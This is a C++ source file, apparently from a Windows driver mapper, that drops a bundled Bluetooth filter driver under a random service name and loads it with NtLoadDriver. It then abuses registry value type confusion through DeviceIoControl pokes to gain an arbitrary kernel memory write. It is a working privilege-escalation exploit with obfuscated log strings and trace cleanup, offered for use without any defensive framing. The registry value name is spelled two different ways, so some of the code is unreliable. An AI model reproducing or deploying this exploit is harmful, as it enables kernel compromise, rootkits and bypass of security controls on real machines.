#include <impl/include.hxx>
#include <kernel/btfilter.hxx>

#include <bcrypt.h>
#include <sstream>
#pragma comment(lib, "bcrypt.lib")

namespace
{
	constexpr ULONG kControlIoctl = 0x00220003;

	/* Vendor command words seen in the driver's command switch.  A poke is only
	 * "right" when the following NtLoadDriver succeeds, so the mapper walks
	 * them. */
	constexpr uint32_t kPokes[ ] = {
		0x00220100, 0x00210200, 0x00130201, 0x001E0100,
		0x001B0100, 0x00190100, 0x001E0200, 0x000D0100,
	};

	/* The driver reads its parameters from this key no matter which service
	 * name the image was loaded under. */
	constexpr wchar_t kParameterKey[ ] = L"SYSTEM\\CurrentControlSet\\Services\\BtFilter\\Parameters";
	constexpr wchar_t kValueName[ ] = L"BtFilterWakeUpEnable";

	struct poke_buffer
	{
		uint32_t command;
		uint8_t  tail[ 60 ];
	};

	HANDLE g_device = INVALID_HANDLE_VALUE;
	std::wstring g_service;
	std::wstring g_file;
	bool g_created_key = false;
	size_t g_poke = 0;

	std::wstring temp_directory( )
	{
		wchar_t buffer[ MAX_PATH ]{};
		const DWORD length = GetTempPathW( MAX_PATH, buffer );
		if ( !length || length >= MAX_PATH )
			return { };
		std::wstring directory( buffer );
		while ( !directory.empty( ) && ( directory.back( ) == L'\\' || directory.back( ) == L'/' ) )
			directory.pop_back( );
		return directory;
	}

	std::wstring random_name( )
	{
		BYTE random[ 8 ]{};
		if ( BCryptGenRandom( nullptr, random, sizeof( random ), BCRYPT_USE_SYSTEM_PREFERRED_RNG ) < 0 )
		{
			const ULONGLONG seed = GetTickCount64( ) ^ ( (ULONGLONG)GetCurrentThreadId( ) << 21 );
			memcpy( random, &seed, sizeof( seed ) );
		}
		static const wchar_t alphabet[ ] = L"abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ";
		std::wstring name;
		for ( BYTE value : random )
			name += alphabet[ value % ( _countof( alphabet ) - 1 ) ];
		return name;
	}

	bool write_file( const std::wstring& path, const uint8_t* data, size_t size )
	{
		HANDLE file = CreateFileW( path.c_str( ), GENERIC_WRITE, 0, nullptr,
			CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr );
		if ( file == INVALID_HANDLE_VALUE )
			return false;
		DWORD written = 0;
		const bool ok = WriteFile( file, data, (DWORD)size, &written, nullptr ) && written == size;
		CloseHandle( file );
		return ok;
	}

	std::wstring service_key( )
	{
		return std::wstring( L"SYSTEM\\CurrentControlSet\\Services\\" ) + g_service;
	}

	bool set_registry_value( DWORD type, const void* data, DWORD size )
	{
		HKEY key = nullptr;
		if ( RegCreateKeyExW( HKEY_LOCAL_MACHINE, kParameterKey, 0, nullptr,
				0, KEY_SET_VALUE, nullptr, &key, nullptr ) != ERROR_SUCCESS )
			return false;
		const LSTATUS status = RegSetValueExW( key, kValueName, 0, type, (const BYTE*)data, size );
		RegCloseKey( key );
		return status == ERROR_SUCCESS;
	}

	bool open_device( )
	{
		if ( g_device != INVALID_HANDLE_VALUE )
			return true;
		g_device = CreateFileW( L"\\\\.\\ATHAMPFL", GENERIC_READ | GENERIC_WRITE,
			FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr, OPEN_EXISTING,
			FILE_ATTRIBUTE_NORMAL, nullptr );
		return g_device != INVALID_HANDLE_VALUE;
	}

	bool pass( )
	{
		if ( !open_device( ) )
			return false;

		poke_buffer request{};
		request.command = kPokes[ g_poke % _countof( kPokes ) ];

		DWORD returned = 0;
		DeviceIoControl( g_device, kControlIoctl, &request, sizeof( request ),
			nullptr, 0, &returned, nullptr );
		return true;
	}

	/* Stage 1: a four byte REG_BINARY is copied straight over the dword, so a
	 * negative value makes the next, longer write take the raw branch instead
	 * of the {length,type} one. */
	bool stamp( )
	{
		const uint8_t capacity[ 4 ] = { 0x00, 0x00, 0x01, 0x80 };
		return set_registry_value( REG_BINARY, capacity, sizeof( capacity ) ) && pass( );
	}

	/* Stage 2: raw bytes over the dword; the first sixteen rebuild the
	 * UNICODE_STRING header, and its Buffer field becomes the write target. */
	bool aim( uint64_t address )
	{
		uint8_t payload[ 0x30 ]{};
		payload[ 2 ] = 0x00;                 /* MaximumLength = 0x1000 */
		payload[ 3 ] = 0x10;
		memcpy( payload + 8, &address, sizeof( address ) );
		return set_registry_value( REG_BINARY, payload, sizeof( payload ) ) && pass( );
	}
}

namespace btfilter
{
	bool is_running( )
	{
		const HANDLE device = CreateFileW( L"\\\\.\\ATHAMPFL", FILE_ANY_ACCESS, 0,
			nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr );
		if ( device == INVALID_HANDLE_VALUE )
			return false;
		CloseHandle( device );
		return true;
	}

	std::wstring service_name( )
	{
		return g_service;
	}

	size_t poke_count( )
	{
		return _countof( kPokes );
	}

	void select_poke( size_t index )
	{
		g_poke = index;
	}

	bool load( )
	{
		if ( g_device != INVALID_HANDLE_VALUE )
			return true;

		const std::wstring directory = temp_directory( );
		if ( directory.empty( ) )
			return false;

		g_service = random_name( );
		g_file = directory + L"\\" + g_service;
		DeleteFileW( g_file.c_str( ) );
		if ( !write_file( g_file, resource::btfilter, sizeof( resource::btfilter ) ) )
			return false;

		/* DriverEntry reads BtFilterWAKE_LEnable from the parameter key while it
		 * initialises, so the key has to exist before the load and the value has
		 * to stay a plain dword: the long REG_BINARY used later is only safe once
		 * the driver is up and being poked through the runtime query. */
		{
			HKEY parameters = nullptr;
			if ( RegCreateKeyW( HKEY_LOCAL_MACHINE, kParameterKey, &parameters ) == ERROR_SUCCESS )
			{
				const DWORD disabled = 0;
				RegSetValueExW( parameters, L"BtFilterWAKE_LEnable", 0, REG_DWORD,
					(const BYTE*)&disabled, sizeof( disabled ) );
				RegCloseKey( parameters );
			}
			else
			{
				util::log_error( skCrypt( "btfilter: parameter key not created" ) );
			}
		}

		const std::wstring image = std::wstring( L"\\??\\" ) + g_file;
		const std::wstring key = service_key( );
		HKEY handle = nullptr;
		if ( RegCreateKeyW( HKEY_LOCAL_MACHINE, key.c_str( ), &handle ) != ERROR_SUCCESS )
		{
			DeleteFileW( g_file.c_str( ) );
			return false;
		}
		const DWORD one = 1;
		RegSetKeyValueW( handle, nullptr, L"ImagePath", REG_EXPAND_SZ, image.c_str( ),
			(DWORD)( image.size( ) * sizeof( wchar_t ) ) );
		RegSetKeyValueW( handle, nullptr, L"Type", REG_DWORD, &one, sizeof( one ) );
		RegCloseKey( handle );

		const std::wstring registry_path =
			std::wstring( L"\\Registry\\Machine\\System\\CurrentControlSet\\Services\\" ) + g_service;
		UNICODE_STRING name{};
		RtlInitUnicodeString( &name, registry_path.c_str( ) );
		const NTSTATUS status = nt::NtLoadDriver( &name );
		if ( !NT_SUCCESS( status ) )
		{
			std::ostringstream stream;
			stream << skCrypt( "btfilter: NtLoadDriver 0x" ) << std::hex << status;
			util::log_error( stream.str( ) );
			RegDeleteTreeW( HKEY_LOCAL_MACHINE, key.c_str( ) );
			DeleteFileW( g_file.c_str( ) );
			return false;
		}
		g_created_key = true;

		if ( !open_device( ) )
		{
			util::log_error( skCrypt( "btfilter: \\\\.\\ATHAMPFL did not open" ) );
			btfilter::unload( );
			return false;
		}
		return true;
	}

	bool unload( )
	{
		if ( g_device != INVALID_HANDLE_VALUE )
		{
			CloseHandle( g_device );
			g_device = INVALID_HANDLE_VALUE;
		}
		if ( g_service.empty( ) )
			return true;

		const std::wstring registry_path =
			std::wstring( L"\\Registry\\Machine\\System\\CurrentControlSet\\Services\\" ) + g_service;
		UNICODE_STRING name{};
		RtlInitUnicodeString( &name, registry_path.c_str( ) );
		const NTSTATUS status = nt::NtUnloadDriver( &name );
		const bool unloaded = NT_SUCCESS( status ) != FALSE;

		/* btfilter installs no DriverUnload, so it reports NOT_STOPPABLE and
		 * stays mapped until the next boot.  Keeping its key describes that
		 * state instead of orphaning it, and the image file is queued for
		 * deletion on reboot below. */
		if ( unloaded )
		{
			const std::wstring key = service_key( );
			RegDeleteTreeW( HKEY_LOCAL_MACHINE, key.c_str( ) );
			if ( g_created_key )
				RegDeleteTreeW( HKEY_LOCAL_MACHINE, kParameterKey );
		}
		else
		{
			util::log( skCrypt( "btfilter: not unloadable, left resident" ) );
		}

		/* The image file stays referenced while the image is mapped, so a
		 * delete right after NtUnloadDriver races it; fall back to a delete on
		 * the next boot when it will not go. */
		bool removed = false;
		for ( int attempt = 0; attempt < 10 && !removed; ++attempt )
		{
			if ( DeleteFileW( g_file.c_str( ) ) )
				removed = true;
			else
				Sleep( 100 );
		}
		if ( !removed )
			MoveFileExW( g_file.c_str( ), nullptr, MOVEFILE_DELAY_UNTIL_REBOOT );

		DefineDosDeviceW( DDD_REMOVE_DEFINITION, L"ATHAMPFL", nullptr );

		g_service.clear( );
		g_file.clear( );
		g_created_key = false;
		return NT_SUCCESS( status );
	}

	bool write_dword( uint64_t address, uint32_t value )
	{
		if ( !address || g_device == INVALID_HANDLE_VALUE )
			return false;

		if ( !stamp( ) || !aim( address ) )
			return false;

		/* One WCHAR plus its terminator is a full dword; the extra two bytes
		 * land in the same page for any aligned target. */
		wchar_t text[ 2 ]{};
		text[ 0 ] = (wchar_t)( value & 0xFFFF );
		text[ 1 ] = (wchar_t)( value >> 16 );
		return set_registry_value( REG_SZ, text, sizeof( text ) + sizeof( wchar_t ) ) && pass( );
	}
}